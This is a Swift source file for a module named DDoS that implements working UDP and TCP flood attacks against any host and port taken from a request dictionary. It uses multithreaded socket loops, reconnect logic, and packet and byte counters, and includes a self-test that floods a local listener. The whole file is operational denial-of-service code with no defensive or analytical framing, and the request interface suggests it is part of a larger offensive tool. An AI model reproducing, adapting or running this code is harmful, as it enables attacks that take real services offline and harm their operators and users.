import Foundation
import Darwin

/// DDoS: UDP и TCP flood. Параметры host/port/duration/threads, счётчики
/// пакетов и байт. Стоп по таймеру.
enum DDoS {
    private final class Counter {
        private let lock = NSLock()
        private var packets = 0
        private var bytes = 0
        func add(_ count: Int) { lock.lock(); packets += 1; bytes += count; lock.unlock() }
        func snapshot() -> (Int, Int) { lock.lock(); defer { lock.unlock() }; return (packets, bytes) }
    }

    static func run(_ request: [String: Any]) -> [String: Any] {
        signal(SIGPIPE, SIG_IGN)
        let op = request["op"] as? String ?? "flood"
        guard op == "flood" else { return ["error": "unknown op: \(op)"] }
        let proto = (request["proto"] as? String ?? "udp").lowercased()
        guard proto == "udp" || proto == "tcp" else { return ["error": "unknown proto: \(proto)"] }

        let host = request["host"] as? String ?? "127.0.0.1"
        let port = (request["port"] as? NSNumber)?.uint16Value ?? 80
        let duration = max(0.1, (request["duration"] as? NSNumber)?.doubleValue ?? 5)
        let threads = max(1, (request["threads"] as? NSNumber)?.intValue ?? 4)

        var address = sockaddr_in()
        address.sin_family = sa_family_t(AF_INET)
        address.sin_port = port.bigEndian
        guard inet_pton(AF_INET, host, &address.sin_addr) == 1 else { return ["error": "bad host: \(host)"] }

        let counter = Counter()
        let deadline = Date().addingTimeInterval(duration)
        let snapshot = address
        DispatchQueue.concurrentPerform(iterations: threads) { _ in
            if proto == "udp" { floodUDP(snapshot, counter, deadline) }
            else { floodTCP(snapshot, counter, deadline) }
        }
        let (packets, bytes) = counter.snapshot()
        return ["ok": true, "proto": proto, "host": host, "port": Int(port),
                "duration": duration, "threads": threads, "packets": packets, "bytes": bytes]
    }

    private static func floodUDP(_ address: sockaddr_in, _ counter: Counter, _ deadline: Date) {
        let fd = socket(AF_INET, SOCK_DGRAM, 0)
        guard fd >= 0 else { return }
        defer { close(fd) }
        let payload = [UInt8](repeating: 0x41, count: 64)
        var target = address
        while Date() < deadline {
            let sent = withUnsafePointer(to: &target) { pointer in
                pointer.withMemoryRebound(to: sockaddr.self, capacity: 1) { address in
                    sendto(fd, payload, payload.count, 0, address, socklen_t(MemoryLayout<sockaddr_in>.size))
                }
            }
            if sent > 0 { counter.add(Int(sent)) }
        }
    }

    private static func floodTCP(_ address: sockaddr_in, _ counter: Counter, _ deadline: Date) {
        let payload = [UInt8](repeating: 0x42, count: 1024)
        var fd: Int32 = -1
        func connectOnce() {
            if fd >= 0 { close(fd) }
            fd = socket(AF_INET, SOCK_STREAM, 0)
            guard fd >= 0 else { return }
            var on: Int32 = 1
            setsockopt(fd, SOL_SOCKET, SO_NOSIGPIPE, &on, socklen_t(MemoryLayout<Int32>.size))
            _ = fcntl(fd, F_SETFL, O_NONBLOCK)
            var target = address
            let result = withUnsafePointer(to: &target) { pointer in
                pointer.withMemoryRebound(to: sockaddr.self, capacity: 1) { address in
                    connect(fd, address, socklen_t(MemoryLayout<sockaddr_in>.size))
                }
            }
            if result != 0 && errno != EINPROGRESS { close(fd); fd = -1 }
        }
        connectOnce()
        while Date() < deadline {
            if fd < 0 { connectOnce(); continue }
            let sent = payload.withUnsafeBytes { send(fd, $0.baseAddress, payload.count, 0) }
            if sent > 0 { counter.add(Int(sent)) }
            else if sent < 0 && (errno == EAGAIN || errno == EWOULDBLOCK) { /* buffered */ }
            else { close(fd); fd = -1 }
        }
        if fd >= 0 { close(fd) }
    }

    static func selfTest() -> [String: Any] {
        let listener = tcpListen(port: 9999)
        if listener >= 0 {
            let deadline = Date().addingTimeInterval(1.4)
            DispatchQueue.global().async {
                while Date() < deadline {
                    let client = accept(listener, nil, nil)
                    if client >= 0 { var buffer = [UInt8](repeating: 0, count: 8192); _ = recv(client, &buffer, buffer.count, 0); close(client) }
                    else { usleep(500) }
                }
            }
        }
        let udp = run(["op": "flood", "proto": "udp", "host": "127.0.0.1",
                       "port": NSNumber(value: 9999), "duration": NSNumber(value: 2), "threads": NSNumber(value: 4)])
        let tcp = run(["op": "flood", "proto": "tcp", "host": "127.0.0.1",
                       "port": NSNumber(value: 9999), "duration": NSNumber(value: 1), "threads": NSNumber(value: 2)])
        if listener >= 0 { close(listener) }
        return ["udp_packets": udp["packets"] ?? 0, "udp_bytes": udp["bytes"] ?? 0,
                "tcp_packets": tcp["packets"] ?? 0, "tcp_bytes": tcp["bytes"] ?? 0]
    }

    private static func tcpListen(port: UInt16) -> Int32 {
        let fd = socket(AF_INET, SOCK_STREAM, 0)
        guard fd >= 0 else { return -1 }
        var on: Int32 = 1
        setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &on, socklen_t(MemoryLayout<Int32>.size))
        var address = sockaddr_in()
        address.sin_family = sa_family_t(AF_INET)
        address.sin_port = port.bigEndian
        address.sin_addr.s_addr = inet_addr("127.0.0.1")
        var target = address
        let bound = withUnsafePointer(to: &target) { pointer in
            pointer.withMemoryRebound(to: sockaddr.self, capacity: 1) {
                bind(fd, $0, socklen_t(MemoryLayout<sockaddr_in>.size))
            }
        }
        guard bound == 0, listen(fd, 128) == 0 else { close(fd); return -1 }
        _ = fcntl(fd, F_SETFL, O_NONBLOCK)
        return fd
    }
}
